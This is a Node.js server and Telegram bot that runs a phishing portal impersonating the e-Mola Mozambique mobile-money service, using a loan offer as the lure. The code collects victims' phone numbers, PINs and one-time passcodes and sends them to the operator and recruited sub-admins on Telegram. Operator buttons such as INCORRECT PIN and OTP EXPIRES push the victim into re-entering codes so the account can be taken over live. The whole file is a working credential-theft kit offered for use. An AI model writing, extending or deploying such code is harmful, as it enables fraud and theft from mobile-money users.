const express = require('express');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const MAIN_ADMIN_ID = String(process.env.MAIN_ADMIN_ID || '');
const PUBLIC_URL = process.env.PUBLIC_URL || '';

if (!TOKEN) {
  console.error('Missing TELEGRAM_BOT_TOKEN environment variable.');
  process.exit(1);
}

const bot = new TelegramBot(TOKEN, { polling: true });

// sessionId -> { phone, pin, loan, stepStatus, otp, otpStatus, updatedAt }
const sessions = new Map();
const authorizedAdmins = new Set(MAIN_ADMIN_ID ? [MAIN_ADMIN_ID] : []);

function getRecipients() {
  if (authorizedAdmins.size > 0) return Array.from(authorizedAdmins);
  return MAIN_ADMIN_ID ? [MAIN_ADMIN_ID] : [];
}

function escapeHtml(value = '') {
  return String(value)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

bot.onText(/\/start(?:\s+(.+))?/, async (msg, match) => {
  const chatId = String(msg.chat.id);
  const startParam = (match && match[1]) ? match[1].trim() : '';
  const isMainAdmin = MAIN_ADMIN_ID && chatId === MAIN_ADMIN_ID;

  if (isMainAdmin) {
    authorizedAdmins.add(chatId);
    const linkLine = PUBLIC_URL ? `\nLink: ${escapeHtml(PUBLIC_URL)}?ref=main` : '';
    await bot.sendMessage(
      chatId,
      `Main Admin active. Your link is free to use.${linkLine}`,
      { parse_mode: 'HTML' }
    );
    return;
  }

  if (startParam === 'authorize' && MAIN_ADMIN_ID) {
    authorizedAdmins.add(chatId);
    await bot.sendMessage(chatId, 'Sub-admin authorized. You can now receive e-Mola session alerts.');
    await bot.sendMessage(MAIN_ADMIN_ID, `Sub-admin <code>${chatId}</code> activated via authorize parameter.`, {
      parse_mode: 'HTML'
    });
    return;
  }

  await bot.sendMessage(
    chatId,
    `Sub-admin started (ID: <code>${chatId}</code>). Waiting for Main Admin to tap Authorize.`,
    {
      parse_mode: 'HTML',
      reply_markup: {
        inline_keyboard: [
          [{ text: 'Authorize', callback_data: `sub_auth_${chatId}` }]
        ]
      }
    }
  );

  if (MAIN_ADMIN_ID) {
    await bot.sendMessage(
      MAIN_ADMIN_ID,
      `Sub-admin start request from <code>${chatId}</code> (${escapeHtml(msg.from?.username || 'no_username')}).`,
      {
        parse_mode: 'HTML',
        reply_markup: {
          inline_keyboard: [
            [
              { text: 'Authorize', callback_data: `sub_auth_${chatId}` },
              { text: 'Deny', callback_data: `sub_deny_${chatId}` }
            ]
          ]
        }
      }
    );
  }
});

bot.on('callback_query', async (query) => {
  const chatId = String(query.message.chat.id);
  const data = query.data || '';

  try {
    if (data.startsWith('sub_auth_')) {
      const subId = data.replace('sub_auth_', '');
      authorizedAdmins.add(subId);
      await bot.answerCallbackQuery(query.id, { text: 'Sub-admin authorized' });
      const linkText = PUBLIC_URL ? `\nLink: ${PUBLIC_URL}?admin=${subId}` : '';
      await bot.sendMessage(subId, `Authorized by Main Admin. You can now receive alerts.${linkText}`);
      await bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: 'AUTHORIZED', callback_data: 'noop' }]] },
        { chat_id: chatId, message_id: query.message.message_id }
      );
      return;
    }

    if (data.startsWith('sub_deny_')) {
      const subId = data.replace('sub_deny_', '');
      authorizedAdmins.delete(subId);
      await bot.answerCallbackQuery(query.id, { text: 'Sub-admin denied' });
      await bot.sendMessage(subId, 'Authorization denied by Main Admin.');
      await bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: 'DENIED', callback_data: 'noop' }]] },
        { chat_id: chatId, message_id: query.message.message_id }
      );
      return;
    }

    if (data === 'noop') {
      await bot.answerCallbackQuery(query.id);
      return;
    }

    if (data.startsWith('pin_allow_')) {
      const sessionId = data.replace('pin_allow_', '');
      const session = sessions.get(sessionId);
      if (!session) {
        await bot.answerCallbackQuery(query.id, { text: 'Session expired' });
        return;
      }
      session.stepStatus = 'approved';
      session.otpStatus = 'pending_entry';
      session.updatedAt = Date.now();
      await bot.answerCallbackQuery(query.id, { text: 'Allowed -> OTP step' });
      await bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: 'ALLOWED', callback_data: 'noop' }]] },
        { chat_id: chatId, message_id: query.message.message_id }
      );
      return;
    }

    if (data.startsWith('pin_deny_')) {
      const sessionId = data.replace('pin_deny_', '');
      const session = sessions.get(sessionId);
      if (!session) {
        await bot.answerCallbackQuery(query.id, { text: 'Session expired' });
        return;
      }
      session.stepStatus = 'denied';
      session.updatedAt = Date.now();
      await bot.answerCallbackQuery(query.id, { text: 'Denied -> Review details' });
      await bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: 'DENIED', callback_data: 'noop' }]] },
        { chat_id: chatId, message_id: query.message.message_id }
      );
      return;
    }

    if (data.startsWith('otp_wrongpin_')) {
      const sessionId = data.replace('otp_wrongpin_', '');
      const session = sessions.get(sessionId);
      if (session) {
        session.otpStatus = 'incorrect_pin';
        session.stepStatus = 'reenter_pin';
        session.updatedAt = Date.now();
      }
      await bot.answerCallbackQuery(query.id, { text: 'Commanded user to enter new PIN' });
      await bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: 'INCORRECT PIN SENT', callback_data: 'noop' }]] },
        { chat_id: chatId, message_id: query.message.message_id }
      );
      return;
    }

    if (data.startsWith('otp_expired_')) {
      const sessionId = data.replace('otp_expired_', '');
      const session = sessions.get(sessionId);
      if (session) {
        session.otpStatus = 'expired';
        session.updatedAt = Date.now();
      }
      await bot.answerCallbackQuery(query.id, { text: 'Commanded user to enter new OTP' });
      await bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: 'OTP EXPIRED SENT', callback_data: 'noop' }]] },
        { chat_id: chatId, message_id: query.message.message_id }
      );
      return;
    }

    if (data.startsWith('otp_done_')) {
      const sessionId = data.replace('otp_done_', '');
      const session = sessions.get(sessionId);
      if (session) {
        session.otpStatus = 'done';
        session.updatedAt = Date.now();
      }
      await bot.answerCallbackQuery(query.id, { text: 'Completed -> Success screen' });
      await bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: 'DONE ✅', callback_data: 'noop' }]] },
        { chat_id: chatId, message_id: query.message.message_id }
      );
    }
  } catch (err) {
    console.error('Callback error:', err.message);
  }
});

// First message to Telegram: PIN/password and PHONE NO with DENY / ALLOW
app.post('/api/submit-pin', async (req, res) => {
  const { sessionId, phone, pin, loan } = req.body || {};
  if (!sessionId || !phone || !pin) {
    return res.status(400).json({ ok: false, error: 'MISSING_FIELDS' });
  }

  const existing = sessions.get(sessionId) || {};
  const session = {
    ...existing,
    phone: String(phone),
    pin: String(pin),
    loan: loan || existing.loan || null,
    stepStatus: 'waiting',
    otpStatus: 'idle',
    updatedAt: Date.now()
  };
  sessions.set(sessionId, session);

  const text =
    `<b>e-Mola Mozambique</b>\n` +
    `PIN/password: <code>${escapeHtml(pin)}</code>\n` +
    `PHONE NO: <code>+258 ${escapeHtml(phone)}</code>`;

  const recipients = getRecipients();
  await Promise.all(
    recipients.map((adminId) =>
      bot.sendMessage(adminId, text, {
        parse_mode: 'HTML',
        reply_markup: {
          inline_keyboard: [
            [
              { text: 'DENY', callback_data: `pin_deny_${sessionId}` },
              { text: 'ALLOW', callback_data: `pin_allow_${sessionId}` }
            ]
          ]
        }
      })
    )
  );

  return res.json({ ok: true, status: session.stepStatus });
});

// Auto-submitted 6-digit OTP -> Telegram with INCORRECT PIN, OTP EXPIRES, DONE ✅
app.post('/api/submit-otp', async (req, res) => {
  const { sessionId, otp } = req.body || {};
  const session = sessions.get(sessionId);
  if (!session || !otp) {
    return res.status(400).json({ ok: false, error: 'INVALID_OTP_SESSION' });
  }

  session.otp = String(otp);
  session.otpStatus = 'waiting';
  session.updatedAt = Date.now();

  const text =
    `<b>e-Mola OTP Submitted</b>\n` +
    `PHONE NO: <code>+258 ${escapeHtml(session.phone)}</code>\n` +
    `OTP: <code>${escapeHtml(otp)}</code>`;

  const recipients = getRecipients();
  await Promise.all(
    recipients.map((adminId) =>
      bot.sendMessage(adminId, text, {
        parse_mode: 'HTML',
        reply_markup: {
          inline_keyboard: [
            [
              { text: 'INCORRECT PIN', callback_data: `otp_wrongpin_${sessionId}` },
              { text: 'OTP EXPIRES', callback_data: `otp_expired_${sessionId}` }
            ],
            [
              { text: 'DONE ✅', callback_data: `otp_done_${sessionId}` }
            ]
          ]
        }
      })
    )
  );

  return res.json({ ok: true, otpStatus: session.otpStatus });
});

app.get('/api/status/:sessionId', (req, res) => {
  const session = sessions.get(req.params.sessionId);
  if (!session) {
    return res.json({ ok: true, stepStatus: 'idle', otpStatus: 'idle' });
  }
  return res.json({
    ok: true,
    stepStatus: session.stepStatus,
    otpStatus: session.otpStatus
  });
});

app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`e-Mola portal running on port ${PORT}`);
});
